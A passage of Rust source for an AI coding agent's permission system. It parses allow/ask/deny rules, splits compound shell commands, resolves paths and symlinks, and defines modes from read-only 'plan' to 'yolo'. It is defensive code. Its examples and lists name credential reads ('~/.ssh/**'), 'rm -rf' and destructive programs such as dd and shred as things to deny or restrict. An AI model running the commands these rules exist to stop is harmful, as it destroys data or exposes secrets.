//! Permission rules decide which tool calls run, ask, or are refused.
//!
//! `[permissions]` in `atelier.toml` holds three lists of rules — `allow`,
//! `ask`, `deny`. A rule is `tool` or `tool(pattern)`:
//!
//! ```toml
//! [permissions]
//! allow = ["bash(git diff *)", "bash(cargo *)", "mcp__github__*"]
//! ask   = ["read(.env*)"]
//! deny  = ["read(~/.ssh/**)", "bash(rm -rf *)"]
//! ```
//!
//! # Decision order
//!
//! Any matching **deny** refuses the call (the model is told which rule, so
//! it can change course); else any matching **ask** prompts, even for a call
//! that would otherwise run unasked; else a matching **allow** runs it; else
//! the tool's own default applies ([`Tool::requires_approval_in`]). The
//! user-global file (`$XDG_CONFIG_HOME/atelier/atelier.toml`) is merged in:
//! the lists are unions, so a deny from either file wins over an allow from
//! either.
//!
//! The project's `allow` list counts only in a project the user has trusted
//! (see [`crate::trust`]): a cloned repository must not be able to approve
//! its own commands. Its `deny` and `ask` lists always count — they only
//! restrict. In an untrusted project, the allow rules in force are the
//! user-global ones and those the user saves with "always" during the
//! session.
//!
//! [`Tool::requires_approval_in`]: crate::tools::Tool::requires_approval_in
//!
//! # What a pattern is matched against
//!
//! The tool part may hold `*` wildcards (`mcp__github__*`). The pattern is
//! matched against the call's *subject*, which depends on the tool:
//!
//! - **`bash`** — the command line. `*` matches any run of characters, except
//!   that a *trailing* `*` means "and any arguments": what precedes it must be
//!   whole words. `git diff *` and `git diff*` both match `git diff` and
//!   `git diff --stat`, and neither matches `git diffx`. (`**` at the end is
//!   the escape hatch: `./scripts/**` matches `./scripts/build.sh -v`.) A
//!   pattern without a trailing `*` must match the whole command. Matching is
//!   on the command's words after the shell's quoting is undone, joined by
//!   single spaces.
//!
//!   A compound command is taken apart first (see [`shell`]): every simple
//!   command in it — across `&&`, `||`, `;`, `|`, `&`, newlines, inside
//!   `$(…)`, backticks and `sh -c '…'` — is judged on its own. Deny and ask
//!   rules fire if *any* part matches (they also look through `sudo`, `env`,
//!   `VAR=x`, `/bin/` prefixes and the like, and at the raw line); allow
//!   needs *every* part matched by an allow rule. A part is never
//!   auto-allowed if it redirects output to a file, sets variables
//!   (`FOO=1 cmd`, unless the rule spells the assignment out), computes its
//!   command name, or sits in shell control flow. A command the splitter
//!   cannot follow is never auto-allowed by a pattern rule; deny and ask
//!   still see it through a cruder reading.
//!
//! - **file tools** (`read`, `write`, `edit`, `multiedit`, `apply_patch`,
//!   `notebook_edit`) — the path, made absolute and normalized lexically,
//!   exactly as [`tools::confine`](crate::tools::confine) does (so `a/../../x`
//!   is judged as what it resolves to, and symlinks are not followed). The
//!   pattern is a glob (`*` within a path component, `**` across them): `~/…`
//!   is the home directory, `/…` absolute, one containing a `/` is relative
//!   to the project root, and one without (`.env*`) names a file in any
//!   directory. A pattern naming a directory covers what is under it.
//!   `apply_patch` has several paths: any one matching is enough to deny or
//!   ask, all must match to allow.
//!
//! - **directory tools** (`grep`, `glob`, `ls`, `tree`) — the path the call
//!   starts from (its `path`, the project root when it has none), read and
//!   matched like a file tool's. `grep`, `glob` and `tree` also read what is
//!   below a directory, so a call is judged as all of that: deny and ask
//!   fire when the pattern matches the start *or could match something
//!   below it*; allow needs the pattern to cover the start, and with it
//!   everything below. (A pattern holding a `"` is one written for the JSON
//!   arguments, which is what these tools were matched on before: it still
//!   is.)
//!
//! - **`web_fetch`** — the URL: `domain:example.com` matches that host and its
//!   subdomains; anything else is a `*` glob over the whole URL. A redirect
//!   the fetch meets is decided as a fetch of the address it names, before
//!   it is followed and while the fetch waits (see [`redirect`]).
//!
//! - **anything else** (MCP tools, `node`, …) — the arguments as compact JSON
//!   (object keys sorted), with `*` matching any run of characters.
//!
//! A rule without a pattern covers the whole tool, which is what a bare name
//! in `allow` has always meant.
//!
//! # "Always"
//!
//! Answering "always" at a prompt saves the narrowest rule that would have
//! let the call through ([`Policy::propose`]), not the whole tool:
//! `bash(cargo test *)`, `web_fetch(domain:docs.rs)`. Where no narrow rule
//! makes sense — an open-ended launcher such as `sh`, `env`, `xargs`, `sudo`
//! or `python -c`, a command that cannot be followed — the call runs once and
//! nothing is saved.
//!
//! # Modes
//!
//! A [`Mode`] sets how much runs unasked where no rule decides, and is judged
//! here, next to the rules, so there is one decision ([`judge`]) for every
//! caller:
//!
//! - **`plan`** — read-only. A call that can modify something
//!   ([`Tool::mutates`](crate::tools::Tool::mutates)) is refused, with a
//!   message telling the model to investigate and present a plan. The one
//!   way through is `bash` with a command that allow rules *with a pattern*
//!   cover (`bash(git log *)`) and that is known to only read (see
//!   [`readonly`]): the user has named the command, and a rule that names
//!   `git` does not make `git push` a way of looking. A whole-tool `bash`
//!   rule does not count — it names nothing — and neither does a prompt:
//!   nobody is asked to approve a change in plan mode.
//! - **`ask-edits`** — the modifying tools that normally run unasked because
//!   they are confined to the project (`write`, `edit`, …) ask first, unless
//!   an allow rule covers the call.
//! - **`auto-edit`** — the default: the tools' own defaults apply.
//! - **`yolo`** — every prompt is answered yes (`ATELIER_APPROVE=all`).
//!
//! Deny rules refuse in every mode, and an ask rule prompts in every mode
//! but `yolo`.
//!
//! # The approval reviewer
//!
//! Where all of the above comes to *ask*, an optional model can answer
//! first — see [`reviewer`]. It is consulted in one place, [`reviewed`],
//! which both [`approve_with`] (a session with an interface) and
//! [`approve_unattended`] (a background subagent) go through, and it only
//! ever stands in for the prompt: nothing that decided without asking is
//! put to it.

pub(crate) mod readonly;
pub(crate) mod redirect;
pub mod reviewer;
pub mod screen;
pub(crate) mod shell;

use std::path::{Path, PathBuf};
use std::sync::OnceLock;
use std::sync::atomic::{AtomicBool, Ordering};

use anyhow::{Context, Result, bail};
use globset::GlobBuilder;
use serde::{Deserialize, Serialize};
use serde_json::{Value, json};

use crate::agent::{Approval, Ui};
use crate::settings::{Defaults, Permissions, Settings};
use crate::tools;
use crate::trust::Trust;

/// The tool result for a call the user refused at the prompt.
pub const DENIED: &str = "error: the user denied permission to run this tool.";

/// How much the agent may do without asking (see the module docs).
#[derive(Debug, Clone, Copy, PartialEq, Eq, Default, Serialize, Deserialize)]
#[serde(rename_all = "kebab-case")]
pub enum Mode {
    /// Read-only: calls that can modify something are refused.
    Plan,
    /// Inspect the checkout and delegate edits to standalone Azusa workers.
    Delegate,
    /// Modifying tools ask, even those confined to the project.
    AskEdits,
    /// Tools confined to the project run; the rest ask.
    #[default]
    AutoEdit,
    /// Every prompt is answered yes.
    Yolo,
}

impl Mode {
    /// Every mode, from the most careful to the least.
    pub const ALL: [Mode; 5] = [
        Mode::Plan,
        Mode::Delegate,
        Mode::AskEdits,
        Mode::AutoEdit,
        Mode::Yolo,
    ];

    /// Where it stands in [`ALL`](Self::ALL): the lower, the more careful.
    pub fn strictness(self) -> usize {
        Self::ALL.iter().position(|m| *m == self).unwrap_or(0)
    }

    /// The name the user selects it by.
    pub fn name(self) -> &'static str {
        match self {
            Mode::Plan => "plan",
            Mode::Delegate => "delegate",
            Mode::AskEdits => "ask-edits",
            Mode::AutoEdit => "auto-edit",
            Mode::Yolo => "yolo",
        }
    }

    /// One line on what the mode does, for `/mode`.
    pub fn summary(self) -> &'static str {
        match self {
            Mode::Plan => "read-only: the agent investigates and proposes; changes are refused",
            Mode::Delegate => "inspect here, run tests and delegate changes to nixvm workers",
            Mode::AskEdits => "asks before every file change, command and network access",
            Mode::AutoEdit => "file changes inside the project run; commands and the network ask",
            Mode::Yolo => "nothing asks (deny rules still refuse)",
        }
    }

    /// The mode called `name`; the error is the message for the user. A
    /// misspelt mode is never read as some other one: the caller must stop.
    pub fn parse(name: &str) -> Result<Self, String> {
        Self::ALL
            .into_iter()
            .find(|m| m.name() == name.trim())
            .ok_or_else(|| {
                format!("unknown mode '{name}' (plan, delegate, ask-edits, auto-edit, yolo)")
            })
    }

    /// `ATELIER_MODE`, if set. `Err` when it names no mode.
    pub fn from_env() -> Result<Option<Self>, String> {
        match std::env::var("ATELIER_MODE") {
            Ok(v) if !v.trim().is_empty() => Self::parse(&v)
                .map(Some)
                .map_err(|e| format!("ATELIER_MODE: {e}")),
            _ => Ok(None),
        }
    }

    /// The mode a session starts in when neither `--mode` nor `ATELIER_MODE`
    /// chose one: `ATELIER_APPROVE=all` is `yolo`, as it always was; else
    /// `[defaults] mode`; else `[defaults] approve = true` is `yolo`; else
    /// `auto-edit`. `ATELIER_APPROVE` set to anything else switches off
    /// `[defaults] approve`, as before.
    pub fn configured(defaults: &Defaults) -> Self {
        let approve = std::env::var("ATELIER_APPROVE").ok();
        Self::resolve(approve.as_deref(), defaults)
    }

    /// Use VM delegation as the Git project default, after user choices.
    pub(crate) fn for_project(defaults: &Defaults, root: &Path) -> Self {
        let mode = Self::configured(defaults);
        if mode == Self::AutoEdit
            && crate::settings::file_mode(defaults).is_none()
            && crate::workers::git_project(root)
        {
            Self::Delegate
        } else {
            mode
        }
    }

    /// [`configured`](Self::configured), given the value of `ATELIER_APPROVE`.
    fn resolve(approve: Option<&str>, defaults: &Defaults) -> Self {
        match approve {
            Some("all" | "yes" | "1") => Mode::Yolo,
            Some(_) => defaults.mode.unwrap_or_default(),
            None => defaults.mode.unwrap_or(if defaults.approve == Some(true) {
                Mode::Yolo
            } else {
                Mode::AutoEdit
            }),
        }
    }

    /// What the model is told about the mode at the start of a turn, if
    /// anything: in plan mode, so that it plans instead of finding the wall
    /// by trial; and, once it has been told that, when plan mode is over
    /// (`was_told`), since the earlier statement may still be in front of it.
    pub fn note(self, was_told: bool) -> Option<String> {
        match self {
            Mode::Delegate => Some(
                "DELEGATE MODE. Keep the host checkout read-only. Inspect with read, grep, glob, symbols, vm_git status and issues. Use vm_test for commands and tests on a disposable offline copy of committed HEAD. Use vm_task for every coding task. Choose its agent from the available CLIs for each task independently of the main AI. Give the worker a complete prompt. For independent tasks or tests set background=true, track job IDs with vm_git jobs, wait or cancel, and collect results before ending the session. Review each worker ID with vm_git diff and log, pass it as from for further work or tests, and use vm_git rebase if HEAD advanced or with onto to combine worker results offline. Merge only after review and authorization. Host bash, file edits and ordinary task calls are unavailable.".into()
            ),
            Mode::Plan => Some(
                "PLAN MODE (read-only) is on. Tools that can change anything — write, edit, \
                 multiedit, apply_patch, notebook_edit, node, bash (but for commands that only \
                 read and that the user's allow rules name), saving or deleting memories, MCP \
                 tools not marked read-only — are refused. Investigate with the read-only tools (read, grep, \
                 glob, ls, tree, symbols, web_fetch, web_search), then present a concrete plan of the changes you would make and stop. The user \
                 will switch modes to let you carry it out."
                    .to_string(),
            ),
            _ if was_told => Some(format!(
                "Plan mode is off (the mode is now {self}): the tools it refused are \
                 available again."
            )),
            _ => None,
        }
    }
}

impl std::fmt::Display for Mode {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.write_str(self.name())
    }
}

/// Tools whose subject is a path.
const FILE_TOOLS: &[&str] = &[
    "read",
    "write",
    "edit",
    "multiedit",
    "apply_patch",
    "notebook_edit",
];

/// Tools whose subject is the path they start from, and — but for `ls`,
/// which lists one directory — everything below it.
const WALK_TOOLS: &[&str] = &["grep", "glob", "ls", "tree"];

/// Programs that run whatever they are handed: "always" never turns a call
/// to one of these into a rule.
const LAUNCHERS: &[&str] = &[
    "sh",
    "bash",
    "zsh",
    "dash",
    "ksh",
    "fish",
    "csh",
    "tcsh",
    "env",
    "xargs",
    "sudo",
    "doas",
    "su",
    "eval",
    "exec",
    "command",
    "builtin",
    "source",
    ".",
    "time",
    "nohup",
    "nice",
    "timeout",
    "watch",
    "parallel",
    "ssh",
    "nix-shell",
];

/// Interpreters: `python script.py …` can become a rule, `python -c …` (or
/// any other option first, or stdin) cannot.
const INTERPRETERS: &[&str] = &[
    "python", "python2", "python3", "node", "deno", "bun", "perl", "ruby", "php", "lua", "awk",
];

/// Programs whose first argument is a subcommand, so a useful rule keeps two
/// words (`git status`, not `git`).
const SUBCOMMAND_TOOLS: &[&str] = &[
    "git",
    "cargo",
    "npm",
    "pnpm",
    "yarn",
    "go",
    "docker",
    "podman",
    "kubectl",
    "helm",
    "gh",
    "pip",
    "pip3",
    "uv",
    "poetry",
    "rustup",
    "apt",
    "apt-get",
    "brew",
    "dotnet",
    "mvn",
    "gradle",
    "nix",
    "jj",
    "hg",
    "svn",
    "terraform",
    "systemctl",
    "composer",
    "bundle",
];

/// Programs too destructive to generalize from one approval: "always" saves
/// the exact command, never `rm *`.
const EXACT_ONLY: &[&str] = &[
    "rm", "rmdir", "dd", "shred", "chmod", "chown", "kill", "killall", "pkill", "truncate",
];

/// Which file a rule came from.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Source {
    /// `<project>/atelier.toml`.
    Project,
    /// `$XDG_CONFIG_HOME/atelier/atelier.toml`.
    User,
}

impl Source {
    /// `project` or `user`.
    fn word(self) -> &'static str {
        match self {
            Source::Project => "project",
            Source::User => "user",
        }
    }

    fn describe(self, root: &Path) -> String {
        match self {
            Source::Project => format!("project, {}", Settings::path(root).display()),
            Source::User => match Settings::user_dir() {
                Some(dir) => format!("user, {}", Settings::path(&dir).display()),
                None => "user".to_string(),
            },
        }
    }
}

/// One parsed rule: `tool` or `tool(pattern)`.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Rule {
    /// As written.
    text: String,
    /// The tool name, possibly with `*` wildcards.
    tool: String,
    /// `None`: the whole tool.
    pattern: Option<String>,
}

impl Rule {
    /// Parse `tool` or `tool(pattern)`. The pattern runs from the first `(`
    /// to the closing `)` at the very end, so it may hold parentheses itself.
    pub fn parse(text: &str) -> Result<Self, String> {
        let text = text.trim();
        let (tool, pattern) = match text.split_once('(') {
            None => (text, None),
            Some((tool, rest)) => {
                let pattern = rest
                    .strip_suffix(')')
                    .ok_or("a rule with a pattern must end with `)`")?
                    .trim();
                if pattern.is_empty() {
                    return Err("the pattern is empty".into());
                }
                // `tool(*)` is the whole tool, however the subject is read.
                (tool, Some(pattern).filter(|p| *p != "*"))
            }
        };
        if tool.is_empty() {
            return Err("the tool name is missing".into());
        }
        if tool.contains(|c: char| c.is_whitespace() || c == ')') {
            return Err("write `tool` or `tool(pattern)`".into());
        }
        if let Some(p) = pattern
            && (FILE_TOOLS.contains(&tool) || (WALK_TOOLS.contains(&tool) && !json_pattern(p)))
            && let Err(e) = GlobBuilder::new(p).build()
        {
            return Err(format!("not a valid path glob: {e}"));
        }
        Ok(Self {
            text: text.to_string(),
            tool: tool.to_string(),
            pattern: pattern.map(str::to_string),
        })
    }

    /// Whether the rule is about `tool` at all.
    fn names(&self, tool: &str) -> bool {
        wild(&self.tool, tool)
    }
}

/// A rule and where it came from.
#[derive(Debug, Clone)]
struct Entry {
    rule: Rule,
    source: Source,
}

/// The rule behind a decision.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Matched {
    pub rule: String,
    pub source: Source,
}

impl Entry {
    fn matched(&self) -> Matched {
        Matched {
            rule: self.rule.text.clone(),
            source: self.source,
        }
    }
}

/// What the rules say about a call.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Decision {
    /// A deny rule matched: refuse.
    Deny,
    /// An ask rule matched, or the command cannot be followed: prompt.
    Ask,
    /// Allow rules cover the call: run.
    Allow,
    /// No rule decides: the tool's own default applies.
    Default,
}

/// A [`Decision`] with its explanation.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Verdict {
    pub decision: Decision,
    /// The rule that decided, if one did.
    pub by: Option<Matched>,
    /// How the call was read — per part of a compound command.
    pub notes: Vec<String>,
}

/// What a rule's pattern is matched against, by kind of tool.
enum Subject {
    Bash {
        /// The simple commands the line would run, or why it can't be
        /// followed.
        parts: Result<Vec<shell::Part>, String>,
        /// Every reading of the line a restrictive rule is tried on.
        forms: Vec<String>,
    },
    /// The paths a file tool's call names.
    Paths(Vec<Spot>),
    /// What a directory tool reads.
    Walk {
        /// Where it starts: absolute, lexically normalized.
        start: PathBuf,
        /// Where that leads, when it is reached through a symlink (see
        /// [`Spot::led`]).
        led: Option<PathBuf>,
        /// What of the paths below `start` it reads too.
        reach: Reach,
        /// The arguments, for a pattern written for them (see
        /// [`json_pattern`]).
        json: String,
    },
    Url {
        url: String,
        host: Option<String>,
    },
    Json(String),
}

/// A path a call names, as the rules read it.
///
/// An allow rule is matched against the path as it is written — the same
/// reading as [`tools::confine`]. A deny or an ask rule is about a *file*,
/// and holds for it by whatever name the call reaches it: the path as
/// written, and where that leads when a symlink is on the way.
#[derive(Debug, Clone, PartialEq, Eq)]
pub(crate) struct Spot {
    /// Absolute and lexically normalized.
    written: PathBuf,
    /// The same file with every symlink on the way resolved, when that is
    /// another path ([`led_to`]).
    led: Option<PathBuf>,
}

impl Spot {
    /// `path` as a call of a tool rooted at `root` names it.
    fn of(root: &Path, path: &str) -> Self {
        let written = absolute(root, path);
        Spot {
            led: led_to(&written),
            written,
        }
    }

    /// The path as written, then where it leads.
    fn both(&self) -> impl Iterator<Item = &Path> {
        std::iter::once(self.written.as_path()).chain(self.led.as_deref())
    }
}

/// Where the absolute `path` leads when a symlink is on the way to it: the
/// same path with its links resolved — those of the nearest directory above
/// it that exists, for a file that is not there yet. `None` when that is
/// `path` as it is written, which is the usual case.
///
/// A second *name* for a file is all this can find. A hard link is a second
/// name too, and nothing tells it from the first: the rules cannot see
/// through one (see `docs/permissions.md`).
pub(crate) fn led_to(path: &Path) -> Option<PathBuf> {
    for above in path.ancestors() {
        let Ok(real) = std::fs::canonicalize(above) else {
            continue;
        };
        let rest = path.strip_prefix(above).ok()?;
        let real = match rest.as_os_str().is_empty() {
            true => real,
            false => real.join(rest),
        };
        return (real != path).then_some(real);
    }
    None
}

/// Whether deny and ask rules match paths without regard to case: on the
/// systems whose usual file system opens `.env` when asked for `.ENV`.
/// Elsewhere a name in another case is another file, and a rule says so.
const FOLD_CASE: bool = cfg!(any(target_os = "macos", windows));

/// How far below the path it starts from a directory tool reads.
#[derive(Clone, Copy, PartialEq, Eq)]
enum Reach {
    /// Nothing: it was pointed at a file.
    Itself,
    /// The entries of the directory (`ls`).
    Entries,
    /// Everything under it (`grep`, `glob`, `tree`).
    All,
}

impl Subject {
    fn of(tool: &str, args: &Value, root: &Path) -> Self {
        if tool == "bash" {
            let command = args.get("command").and_then(Value::as_str).unwrap_or("");
            let parts = shell::split(command);
            let mut forms = vec![command.split_whitespace().collect::<Vec<_>>().join(" ")];
            match &parts {
                Ok(parts) => {
                    forms.extend(parts.iter().flat_map(|p| shell::restrict_forms(&p.words)))
                }
                Err(_) => forms.extend(shell::rough_forms(command)),
            }
            Subject::Bash { parts, forms }
        } else if FILE_TOOLS.contains(&tool) {
            let named = if tool == "apply_patch" {
                tools::apply_patch::target_paths(args)
            } else {
                tools::path_arg(args)
                    .map(|p| vec![p.to_string()])
                    .unwrap_or_default()
            };
            Subject::Paths(named.iter().map(|p| Spot::of(root, p)).collect())
        } else if WALK_TOOLS.contains(&tool) {
            // Exactly what the tools read: `path`, and without one the
            // project root.
            let path = args.get("path").and_then(Value::as_str).unwrap_or(".");
            let start = absolute(root, path);
            Subject::Walk {
                led: led_to(&start),
                // A file has nothing below it, and `ls` lists one
                // directory. Anything else — a path that is not there
                // included — is taken for a directory that is read through.
                reach: match tool {
                    _ if start.is_file() => Reach::Itself,
                    "ls" => Reach::Entries,
                    _ => Reach::All,
                },
                start,
                json: args.to_string(),
            }
        } else if tool == "web_fetch" {
            let url = args.get("url").and_then(Value::as_str).unwrap_or("");
            Subject::Url {
                url: url.to_string(),
                host: url_host(url),
            }
        } else {
            Subject::Json(args.to_string())
        }
    }
}

/// `path` as the file tools resolve it: against the root, `.`/`..` folded,
/// symlinks left alone (the same reading as `tools::confine`).
fn absolute(root: &Path, path: &str) -> PathBuf {
    tools::normalize(&root.join(path))
}

/// The active rules, from both files.
#[derive(Clone)]
pub struct Policy {
    deny: Vec<Entry>,
    ask: Vec<Entry>,
    allow: Vec<Entry>,
    /// Rules that did not parse (and so are not applied), and other trouble
    /// the user should hear about.
    problems: Vec<String>,
    /// For `~/` in path patterns.
    home: Option<PathBuf>,
    /// `[permissions.reviewer]`: the project's table if it has one (the
    /// caller passes the rules as they apply, so an untrusted project's
    /// cannot switch the reviewer on), else the user's.
    reviewer: Option<reviewer::Setup>,
    /// `[plan] reads`: the commands the user vouches for as only reading
    /// (see [`Policy::objection`]). The user's own file's come with
    /// [`load`](Self::load); a project's are added by whoever knows that
    /// the project is trusted ([`vouching`](Self::vouching)).
    reads: Vec<Vouched>,
}

/// One entry of `[plan] reads`: a command taken to only read.
#[derive(Debug, Clone, PartialEq, Eq)]
struct Vouched {
    /// A `bash` pattern, matched as an allow rule's is.
    pattern: String,
    source: Source,
}

/// What plan mode makes of one simple command ([`Policy::reading`]).
enum Reading<'a> {
    /// atelier knows it to only read.
    Known,
    /// The user vouches for it, by this entry.
    Vouched(&'a Vouched),
    /// This entry matches it, but the shell computes some of its words.
    Computed(&'a Vouched),
    /// Nobody says it only reads: why atelier does not.
    Unknown(String),
}

impl Policy {
    /// The policy for `project` rules over `user` ones.
    pub fn new(project: &Permissions, user: &Permissions, home: Option<PathBuf>) -> Self {
        let setup = |perms: &Permissions, source| {
            let settings = perms.reviewer.clone()?;
            Some(reviewer::Setup { settings, source })
        };
        let mut policy = Self {
            deny: Vec::new(),
            ask: Vec::new(),
            allow: Vec::new(),
            problems: Vec::new(),
            home,
            reviewer: setup(project, Source::Project).or_else(|| setup(user, Source::User)),
            reads: Vec::new(),
        };
        for (perms, source) in [(project, Source::Project), (user, Source::User)] {
            for (name, texts) in [
                ("deny", &perms.deny),
                ("ask", &perms.ask),
                ("allow", &perms.allow),
            ] {
                for text in texts {
                    match Rule::parse(text) {
                        Ok(rule) => {
                            let list = match name {
                                "deny" => &mut policy.deny,
                                "ask" => &mut policy.ask,
                                _ => &mut policy.allow,
                            };
                            list.push(Entry { rule, source });
                        }
                        Err(e) => policy.problems.push(format!(
                            "ignored {name} rule `{text}` ({}): {e}",
                            source.word()
                        )),
                    }
                }
            }
        }
        policy
    }

    /// The policy for a session: the project's rules over the user-global
    /// file's, which is read once per process — and with it the commands
    /// that file vouches for (`[plan] reads`).
    pub fn load(project: &Permissions) -> Self {
        static USER: OnceLock<(Permissions, Vec<String>, Option<String>)> = OnceLock::new();
        let (user, reads, error) =
            USER.get_or_init(
                || match Settings::user_dir().map(|dir| Settings::load(&dir)) {
                    Some(Ok(settings)) => (settings.permissions, settings.plan.reads, None),
                    Some(Err(e)) => (
                        Permissions::default(),
                        Vec::new(),
                        Some(format!("user permission rules not loaded: {e:#}")),
                    ),
                    None => (Permissions::default(), Vec::new(), None),
                },
            );
        let home = std::env::var_os("HOME").map(PathBuf::from);
        let mut policy = Self::new(project, user, home);
        policy.problems.extend(error.clone());
        policy.vouch(reads, Source::User);
        policy
    }

    /// This policy with the project's `[plan] reads` — `commands` as they
    /// apply, so none of an untrusted project's
    /// ([`Trust::plan_reads`](crate::trust::Trust::plan_reads)).
    pub fn vouching(&self, commands: &[String]) -> Self {
        let mut policy = self.clone();
        policy.vouch(commands, Source::Project);
        policy
    }

    /// Take `commands`, entries of a `[plan] reads`, as only reading. An
    /// entry has to name its program: one that starts with a wildcard
    /// would vouch for programs nobody named.
    fn vouch(&mut self, commands: &[String], source: Source) {
        for text in commands {
            let pattern = text.split_whitespace().collect::<Vec<_>>().join(" ");
            let program = pattern.split(' ').next().unwrap_or("");
            if program.is_empty() || program.contains(['*', '(']) {
                let problem = format!(
                    "ignored `[plan] reads` entry `{text}` ({}): it has to start with the \
                     name of a program, as the pattern of a `bash(…)` rule does",
                    source.word()
                );
                if !self.problems.contains(&problem) {
                    self.problems.push(problem);
                }
            } else if self.reads.iter().all(|v| v.pattern != pattern) {
                self.reads.push(Vouched { pattern, source });
            }
        }
    }

    /// What plan mode makes of `part`, one simple command of a line the
    /// allow rules cover: atelier knows it to only read ([`readonly`]), or
    /// `[plan] reads` vouches for it, or neither.
    ///
    /// An entry is matched as the pattern of a `bash(…)` rule is, against
    /// the command as written — and that is all it vouches for: where the
    /// shell computes some of the words, what runs is not what was matched.
    fn reading(&self, part: &shell::Part) -> Reading<'_> {
        let Some(why) = readonly::objection(part) else {
            return Reading::Known;
        };
        match self.vouched(part) {
            Some(by) if part.computed => Reading::Computed(by),
            Some(by) => Reading::Vouched(by),
            None => Reading::Unknown(why),
        }
    }

    /// Why plan mode does not take `part` to only read; `None` when it
    /// does.
    fn objection(&self, part: &shell::Part) -> Option<String> {
        match self.reading(part) {
            Reading::Known | Reading::Vouched(_) => None,
            Reading::Unknown(why) => Some(why),
            Reading::Computed(by) => Some(format!(
                "`{}` is taken to only read as written (`{}` in `[plan] reads`), and the \
                 shell computes some of its words",
                shell::render(&part.words),
                by.pattern
            )),
        }
    }

    /// The `[plan] reads` entry that covers `part`, if one does.
    fn vouched(&self, part: &shell::Part) -> Option<&Vouched> {
        let line = readonly::command_line(part);
        self.reads.iter().find(|v| bash_match(&v.pattern, &line))
    }

    /// `[plan] reads` as it is in force, each entry with the file it is
    /// from: "`kubectl get *` (user), `terraform show *` (project)".
    fn reads_listed(&self) -> String {
        let entry = |v: &Vouched| format!("`{}` ({})", v.pattern, v.source.word());
        self.reads.iter().map(entry).collect::<Vec<_>>().join(", ")
    }

    /// The approval reviewer, if one is switched on.
    pub fn reviewer(&self) -> Option<&reviewer::Setup> {
        self.reviewer.as_ref().filter(|r| r.settings.enabled)
    }

    /// This policy with more project allow rules — to try rules out before
    /// saving them. `None` if one does not parse.
    fn with_allow(&self, rules: &[String]) -> Option<Self> {
        let mut policy = self.clone();
        for text in rules {
            policy.allow.push(Entry {
                rule: Rule::parse(text).ok()?,
                source: Source::Project,
            });
        }
        Some(policy)
    }

    /// This policy without the allow rules that cover a whole tool: what is
    /// allowed under it is allowed by a rule that names it.
    fn naming_rules(&self) -> Self {
        let mut policy = self.clone();
        policy.allow.retain(|e| e.rule.pattern.is_some());
        policy
    }

    /// What the rules say about calling `tool` with `args`, for a call
    /// that is judged whole ([`Runs::Child`]): a directory tool's stands for
    /// every path it would come to, so a deny rule that names something
    /// below its start refuses it.
    pub fn decide(&self, tool: &str, args: &Value, root: &Path) -> Verdict {
        self.decide_as(tool, args, root, Runs::Child)
    }

    /// [`decide`](Self::decide), given who `runs` the call once it is let
    /// through — which is what says how much of a directory tool's call the
    /// rules can keep paths out of, rather than refuse it (see [`Runs`]).
    /// Everything else is the same for all three: a deny rule that matches
    /// the path the call starts from refuses it, and an ask rule asks for
    /// what it matches or reaches.
    pub fn decide_as(&self, tool: &str, args: &Value, root: &Path, runs: Runs) -> Verdict {
        let subject = Subject::of(tool, args, root);
        let shown = shown(tool, args, root, runs, &subject);
        for (list, decision) in [(&self.deny, Decision::Deny), (&self.ask, Decision::Ask)] {
            // What a screen leaves out need not refuse the call.
            let start_only = runs == Runs::Here && decision == Decision::Deny;
            // What nothing leaves out must.
            let below = runs == Runs::Elsewhere;
            let hit = list.iter().find(|e| {
                (e.rule.names(tool) && self.restricts(&e.rule, &subject, root, start_only))
                    || self.read_keeps(&e.rule, &shown, root, below)
            });
            if let Some(entry) = hit {
                return Verdict {
                    decision,
                    by: Some(entry.matched()),
                    notes: self.reach_note(tool, &entry.rule, &subject, root),
                };
            }
        }
        self.allowed(tool, &subject, root)
    }

    /// Whether `rule` is one of `read`'s that keeps a call from running
    /// unasked, for what the call would show (`shown`, see [`shown`]). A
    /// file `read` may not open — or only after asking — is not shown by
    /// another tool either: the rule catches a call pointed at the very
    /// path it names, however the call spells it. What it names *below* a
    /// path a search starts from is left out of the search by whoever runs
    /// it (see [`screen`]) — unless nothing is (`below`): then the rule
    /// catches the call for that too.
    fn read_keeps(&self, rule: &Rule, shown: &[(Spot, Reach)], root: &Path, below: bool) -> bool {
        let Some(pattern) = rule.pattern.as_deref() else {
            return false;
        };
        rule.names("read")
            && !json_pattern(pattern)
            && shown.iter().any(|(spot, reach)| {
                spot.both().any(|path| {
                    self.names_path(pattern, path, root)
                        || (below && self.reaches(pattern, path, *reach, root))
                })
            })
    }

    /// For a directory tool's call that a deny or ask `rule` catches only
    /// through what is below its start: a note saying so — the call is not
    /// itself what the rule names, and one started elsewhere may be fine.
    fn reach_note(&self, tool: &str, rule: &Rule, subject: &Subject, root: &Path) -> Vec<String> {
        let (Some(pattern), Subject::Walk { start, led, .. }) = (&rule.pattern, subject) else {
            return Vec::new();
        };
        // The start itself: by this tool's rule, or by one of `read`'s.
        let at_start = [Some(start), led.as_ref()]
            .into_iter()
            .flatten()
            .any(|path| self.names_path(pattern, path, root));
        if json_pattern(pattern) || at_start {
            return Vec::new();
        }
        let from = match start.strip_prefix(root) {
            Ok(inside) if inside.as_os_str().is_empty() => ".".to_string(),
            Ok(inside) => inside.display().to_string(),
            Err(_) => start.display().to_string(),
        };
        vec![format!(
            "`{tool}` from `{from}` would reach paths the rule names"
        )]
    }

    /// Whether a deny/ask `rule` catches the subject: any reading, any path.
    /// With `start_only`, a directory tool's call is caught only where the
    /// rule matches the path it starts from, not for what it would come to.
    fn restricts(&self, rule: &Rule, subject: &Subject, root: &Path, start_only: bool) -> bool {
        let Some(pattern) = &rule.pattern else {
            return true;
        };
        match subject {
            Subject::Bash { forms, .. } => forms.iter().any(|f| bash_match(pattern, f)),
            Subject::Paths(paths) => (paths.iter())
                .flat_map(Spot::both)
                .any(|p| self.names_path(pattern, p, root)),
            Subject::Walk { json, .. } if json_pattern(pattern) => wild(pattern, json),
            // The start, or anything the call would come to.
            Subject::Walk {
                start, led, reach, ..
            } => [Some(start), led.as_ref()]
                .into_iter()
                .flatten()
                .any(|path| {
                    self.names_path(pattern, path, root)
                        || (!start_only && self.reaches(pattern, path, *reach, root))
                }),
            Subject::Url { url, host } => url_match(pattern, url, host.as_deref()),
            Subject::Json(json) => wild(pattern, json),
        }
    }

